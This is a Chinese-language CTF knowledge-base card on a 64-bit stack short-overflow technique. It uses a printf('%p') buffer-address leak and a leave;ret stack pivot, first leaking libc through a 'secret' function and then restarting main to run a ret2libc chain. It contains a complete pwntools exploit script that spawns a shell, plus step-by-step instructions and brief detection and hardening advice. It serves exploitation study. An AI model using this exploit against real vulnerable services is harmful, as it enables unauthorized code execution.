---
id: binary-pwn-stack-short-overflow-pivot-stack-printf-bufaddr-secret-leak-ret2libc
title: 0x10 短溢出 + printf("%p") 直泄栈缓冲地址：leave;ret 迁回栈先调 secret 泄 puts 再重启 main，读出新栈地址二轮迁移打 ret2libc
type: scenario
domain: binary
path: binary/pwn/stack
technique: short-overflow-leave-ret-pivot-stack-secret-leak-main-restart-ret2libc
tags:
- pwn
- stack
- stack-overflow
- stack-pivot
- leave-ret
- ret2libc
- libc-leak
- printf-leak
- rop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1173
  verified_at: '2026-12-13T16:43:42+08:00'
  notes: 已对照原文全文19图核对：0x10短溢出leave-ret迁回栈、secret中段泄puts、重启后重取新buf地址二轮迁移ret2libc与原文exp一致；已修正libc来源为随题libc.so.6；未填affected_versions
url: /docs/binary/pwn/stack/binary-pwn-stack-short-overflow-pivot-stack-printf-bufaddr-secret-leak-ret2libc/
draft: false
kb_aliases:
- 0x10 溢出栈迁移到栈缓冲区
- printf %p 泄露栈地址栈迁移
- leave ret 迁回 buf
- secret 泄 puts 重启 main 二次迁移
- 栈迁移分阶段 ret2libc
---

## 一句话结论

当 `read(0, buf, 0x40)` 只比 `rbp-0x30` 的 48 字节缓冲区多 0x10（刚好覆盖 saved rbp 与返回地址），且程序用 `printf("%p\n", buf)` 直接打印缓冲区地址时：把 saved rbp 覆盖为 buf 地址、返回地址覆盖为 `leave; ret` gadget，函数尾声两次 `leave` 把栈迁回 buf 中预置的 fake frame，先跳到 secret（`printf("%p\n", &puts)`）泄出 libc，再回到 main 重启；main 重启后重新接收新的 buf 地址（重启会改变栈布局），用同样迁移第二次执行 `pop rdi; /bin/sh; ret; system` 完成 ret2libc。

## 原理

- **短溢出的字节预算**：`__int64 buf[6]` 位于 `rbp-0x30`，`read(0, buf, 0x40)` 恰好多出 0x10 字节——只能覆盖 saved rbp 与返回地址，放不下完整 ROP 链；但 rbp/rip 都可能被改写。
- **`leave; ret` 双跳迁移**：函数尾声 `leave` 先把 rbp 弹成被覆盖的 saved rbp=buf 地址，`ret` 再跳到 `leave; ret` gadget；第二次 `leave` 以 rbp=buf 地址执行 `mov rsp,rbp; pop rbp`，把新 rbp 取成缓冲区第一个 qword，随后 `ret` 取第二个 qword 作为执行目标。于是只要 buf 里预置 fake frame，执行流就进入缓冲区内布置的链。
- **fake frame 调用 secret 泄 libc 再回 main**：缓冲区开头布置 `[0]=0`（第二次 leave 弹出的新 rbp）、`[1]=secret 内 printf 调用点`、`[2]/[3]=secret 的 saved rbp / 返回地址 main`。secret 只执行 `printf("%p\n", &puts)` 打印 puts 的 libc 地址，随后按槽位返回 main。原文特意从 secret 中段（0x4011dd，约 printf 调用处）进入而不是函数开头，避免序言/多余调用带来的栈问题；[2]/[3] 槽位与进入点需按目标二进制 secret 的实际帧布局校准（原文 payload 为 `p64(0)+p64(secret)+p64(0)+p64(main)`）。
- **为什么能两轮利用**：main 重启后程序重新打印 buf 地址并再次 `read(0, buf, 0x40)`，第二轮可以用同样手法再迁移一次；但**重启后栈地址会变**（原文强调第一次泄露 puts 后要重新接收 buf 地址），第二轮必须使用新泄露的 buf 地址，否则迁移到失效栈地址。
- **第二轮链**：`[0]=0`（新 rbp）、`[1]=ret`（16 字节栈对齐）、`[2]=pop rdi`、`[3]=/bin/sh`、`[4]=system`；迁回后 ret gadget 只管对齐，随后 pop rdi→system 执行。payload 末尾仍是 `p64(buf_addr)+p64(leave)`。
- **libc 计算**：secret 打印 `&puts`，`libc_base = leak - libc.sym['puts']`；再取 system、/bin/sh、pop rdi、ret 偏移（原文直接加载题目附带的 libc.so.6 计算偏移）。

## 触发条件

- 64 位 ELF（本例 No PIE、Partial RELRO、无 canary；迁移手法本身不依赖 PIE），栈溢出只够覆盖 saved rbp + 返回地址（read 长度 = 缓冲区 + 0x10）。
- 程序在读取前用 `printf("%p\n", buf)` 或等价方式泄露栈上缓冲区地址。
- 存在 `leave; ret` gadget、一个可直接调用且能泄露 libc 的函数/调用点（如返回 `printf("%p\n",&puts)` 的 secret），以及重启 main 后继续读入的路径。
- 能获得 libc 附件/版本以计算 system、/bin/sh 与 pop rdi/ret 偏移。

## 利用步骤

1. checksec/反编译：确认 buf 位于 `rbp-0x30`、read 长度为 0x40、`printf("%p\n", buf)` 泄露栈地址；记录 vuln 返回、`leave;ret` gadget、secret 内 printf 调用点、main 地址。
2. 第一轮接收 buf 地址；构造 `p64(0)+p64(secret_entry)+p64(0)+p64(main)` 补齐到 0x30，再追加 `p64(buf_addr)+p64(leave)`（0x40 字节）发送。
3. 接收 secret 打印的 puts 地址，`libc_base = leak - libc.sym['puts']`；计算 system、/bin/sh、pop_rdi、ret。
4. 重新接收 main 重启后的提示与新 buf 地址（不要沿用第一轮地址）。
5. 第二轮发送 `p64(0)+p64(ret)+p64(pop_rdi)+p64(binsh)+p64(system)+p64(0)+p64(new_buf_addr)+p64(leave)`。
6. 交互拿 shell；若链在 secret 处崩，按二进制校准 secret 进入点与 [2]/[3] 帧槽。

## PoC

```python
from pwn import *

context(arch='amd64', os='linux')
p = remote('target', 0)
libc = ELF('./libc.so.6')

p.recvuntil(b'fell off')          # 程序提示（按目标调整）
buf_addr = int(p.recv(14), 16)    # printf("%p", buf)
secret_entry = 0x4011dd           # secret 内的 printf 调用点，需按二进制校准
main = 0x40124a
leave = 0x4012f2
ret = 0x40101a

# 第一轮：leave;ret 迁回 buf，调 secret 泄 puts，再回 main
payload  = p64(0) + p64(secret_entry) + p64(0) + p64(main)
payload += p64(0) + p64(0)                      # 补齐到 rbp
payload += p64(buf_addr) + p64(leave)
p.send(payload)

p.recvuntil(b'0x')
libc_base = int(p.recv(12), 16) - libc.sym['puts']
system = libc_base + libc.sym['system']
binsh  = libc_base + next(libc.search(b'/bin/sh'))
pop_rdi = libc_base + 0x2a3e5
ret_align = libc_base + 0x29139

# main 重启后栈会变，重新接收新的 buf 地址
p.recvuntil(b'fell off')
buf_addr = int(p.recv(14), 16)

payload  = p64(0) + p64(ret_align) + p64(pop_rdi) + p64(binsh) + p64(system)
payload += p64(0)
payload += p64(buf_addr) + p64(leave)
p.send(payload)
p.interactive()
```

说明：偏移、secret 进入点与帧槽按目标二进制实测校准；原文用该流程取得 shell。未在本机复现。

## 变体与关联

- 关联：[[binary-pwn-stack-0x10-overflow-printf-rbp-leak-leave-ret-orw]] 同为 0x10 短溢出 + leave;ret 迁回栈缓冲区分段 ROP，但用 `%s` 越界泄 saved rbp 推缓冲区地址、sink 为 seccomp ORW；本卡用程序显式 `printf("%p", buf)` 直泄，并借迁移链调用 secret 泄漏后**重启 main 再做第二次迁移**打 ret2libc。
- 关联：[[binary-pwn-stack-0x10-two-round-read-relay-bss-pivot]] 是 0x10 短溢出两轮 read 接力迁 BSS；本卡迁移目标固定在栈缓冲区，且重启后必须更新栈地址。
- 变体：无 `%p` 泄露时改用 `%s`/`puts` 越界泄 saved rbp 推算 buf 地址；有 canary 需先泄露；seccomp 禁 execve 时把第二轮链换成 ORW。
- 边界：重启后栈地址变化导致旧地址失效（必须重读）；secret 进入点/帧槽不匹配时链在函数尾声崩溃；存在 CET/shadow stack 时返回地址改写不可用。

## 检测与防御

- 编译/代码：`read` 长度严格等于缓冲区；不要用 `printf("%p", buf)` 向用户输出栈地址；启用 canary/PIE/Full RELRO，条件允许时启用 CET。
- 检测：同一连接内程序两次打印栈地址、两次 0x10 边界 read、随后出现 leave;ret 迁移与 pop rdi/system 形态的 ROP；进程在 secret/printf 后用异常栈帧返回 main。
- 审计：搜索 `read(0, buf, sizeof(buf)+0x10)` 且打印 buf 地址的函数，是短溢出栈迁移题的典型入口。
